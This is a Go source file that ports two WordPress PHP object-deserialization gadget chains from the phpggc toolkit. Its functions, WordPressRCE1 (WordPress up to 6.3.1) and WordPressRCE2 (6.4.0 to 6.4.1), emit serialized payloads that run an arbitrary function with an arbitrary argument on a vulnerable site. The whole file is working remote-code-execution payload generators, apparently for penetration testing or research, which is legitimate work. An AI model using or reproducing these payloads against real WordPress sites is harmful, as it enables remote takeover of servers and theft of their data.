package php

// This file ports the gadget chains in phpggc/gadgetchains/WordPress/.
// Each function returns bytes byte-identical to phpggc's CLI output for
// the same chain id and parameters. See README.md for the catalog.

// WordPressRCE1 builds the WordPress <= 6.3.1 chain by cfreal:
// WP_Theme::__toString fires WP_Block_List iteration which triggers
// WpOrg\Requests\Session through nested WP_Theme parent + Hooks. The
// final hook callback invokes function(parameter). Vector: __toString.
func WordPressRCE1(function, parameter string) []byte {
	innerHooks := Object(
		"WpOrg\\Requests\\Hooks",
		Pub("hooks", ArrayOf(Entry(Str("http://p:0/Name"), ArrayOf(
			Entry(Int(0), ArrayOf(Entry(Int(0), Str(function)))),
		)))),
	)
	outerHooks := Object(
		"WpOrg\\Requests\\Hooks",
		Pub("hooks", ArrayOf(Entry(Str("requests.before_request"), ArrayOf(
			Entry(Int(0), ArrayOf(Entry(Int(0), ArrayOf(
				Entry(Int(0), innerHooks),
				Entry(Int(1), Str("dispatch")),
			)))),
		)))),
	)
	session := Object(
		"WpOrg\\Requests\\Session",
		Pub("url", Str("http://p:0")),
		Pub("headers", ArrayOf(Entry(Int(0), Str(parameter)))),
		Pub("options", ArrayOf(Entry(Str("hooks"), outerHooks))),
	)
	innerTheme := Object(
		"WP_Theme",
		Pub("headers", Null()),
		Pub("parent", session),
	)
	registry := Object(
		"WP_Block_Type_Registry",
		Pub("registered_block_types", innerTheme),
	)
	blockList := Object(
		"WP_Block_List",
		Pub("blocks", ArrayOf(Entry(Str("Name"), ArrayOf(
			Entry(Str("blockName"), Str("Parent Theme")),
		)))),
		Pub("registry", registry),
	)

	return Dump(Object(
		"WP_Theme",
		Pub("headers", blockList),
		Pub("parent", Null()),
	))
}

// WordPressRCE2 builds the WordPress 6.4.0-6.4.1 chain by yhk:
// WP_HTML_Token::__destruct fires the on_destroy callback with
// bookmark_name as argument. Vector: __destruct.
func WordPressRCE2(function, parameter string) []byte {
	return Dump(Object(
		"WP_HTML_Token",
		Pub("bookmark_name", Str(parameter)),
		Pub("on_destroy", Str(function)),
	))
}
